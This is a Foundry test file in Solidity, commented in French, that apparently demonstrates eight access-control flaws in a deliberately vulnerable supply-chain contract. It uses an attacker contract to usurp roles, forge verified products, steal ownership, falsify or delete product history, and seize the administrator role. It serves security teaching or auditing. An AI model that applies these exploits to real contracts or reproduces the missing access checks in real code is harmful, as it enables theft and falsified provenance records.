// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test} from "forge-std/Test.sol";
import {SupplyChainTrust} from "../src/SupplyChainTrust_vulnerable.sol";
import {SupplyChainTrust_Attaquant} from "../src/SupplyChainTrust_Attaquant.sol";

// Ces tests prouvent que les failles du contrat VULNERABLE sont exploitables.
// Un test "PASS" signifie ici : l'attaque a reussi.
contract VulnerableTest is Test {
    SupplyChainTrust cible;
    SupplyChainTrust_Attaquant attaquant;

    address fournisseur = address(0xB0B);
    address victime = address(0xC0DE);

    function setUp() public {
        // Le deployeur (ce contrat de test) devient l'administrateur.
        cible = new SupplyChainTrust();
        attaquant = new SupplyChainTrust_Attaquant(address(cible));

        // Produit legitime d'id 0, cree par un fournisseur.
        vm.prank(fournisseur);
        cible.creerProduit("REF001", "Produit authentique");
    }

    // F1 : n'importe qui peut s'enregistrer comme organisme de controle
    function test_F1_enregistrement_sans_controle() public {
        attaquant.usurperRole(victime);
        (string memory nom, SupplyChainTrust.Role role, bool ok) = cible.acteurs(victime);
        assertEq(nom, "Faux controleur");
        assertEq(uint8(role), 5);
        assertTrue(ok);
    }

    // F2 : n'importe qui peut changer le role d'un acteur
    function test_F2_modification_de_role() public {
        cible.enregistrerActeur(victime, "Fournisseur Legitime", SupplyChainTrust.Role.Fournisseur);
        attaquant.modifierRoleVictime(victime);
        (, SupplyChainTrust.Role role, ) = cible.acteurs(victime);
        assertEq(uint8(role), 5);
    }

    // F3 : n'importe qui peut creer un produit, deja "verifie"
    function test_F3_creation_de_faux_produit() public {
        attaquant.creerProduitFake("FAKE001", "Produit contrefait");
        assertEq(cible.prochainIdProduit(), 2);
        assertEq(cible.obtenirProprietaire(1), address(attaquant));
        SupplyChainTrust.Etape[] memory e = cible.obtenirParcours(1);
        assertTrue(e[0].estVerifiee);
    }

    // F4 : n'importe qui peut voler un produit
    function test_F4_vol_de_produit() public {
        assertEq(cible.obtenirProprietaire(0), fournisseur);
        attaquant.volerProduit(0, address(attaquant));
        assertEq(cible.obtenirProprietaire(0), address(attaquant));
    }

    // F5 : n'importe qui peut ajouter une fausse etape
    function test_F5_fausse_etape() public {
        attaquant.ajouterFausseEtape(0);
        SupplyChainTrust.Etape[] memory e = cible.obtenirParcours(0);
        assertEq(e.length, 2);
        assertEq(e[1].nomEtape, "Etape falsifiee");
        assertEq(e[1].acteur, address(attaquant));
    }

    // F6 : n'importe qui peut certifier une etape
    function test_F6_certification_sans_habilitation() public {
        attaquant.ajouterFausseEtape(0);
        attaquant.certifierSansControle(0, 1);
        SupplyChainTrust.Etape[] memory e = cible.obtenirParcours(0);
        assertTrue(e[1].estVerifiee);
        assertEq(e[1].commentaire, "Verifie");
    }

    // F7 : n'importe qui peut supprimer un produit et son historique
    function test_F7_suppression_de_produit() public {
        attaquant.supprimerProduit(0);
        SupplyChainTrust.Etape[] memory e = cible.obtenirParcours(0);
        assertEq(e.length, 0);
        assertEq(cible.obtenirProprietaire(0), address(0));
    }

    // F8 : n'importe qui peut devenir administrateur
    function test_F8_prise_de_l_administration() public {
        assertEq(cible.administrateur(), address(this));
        attaquant.prendreAdministration(victime);
        assertEq(cible.administrateur(), victime);
    }
}
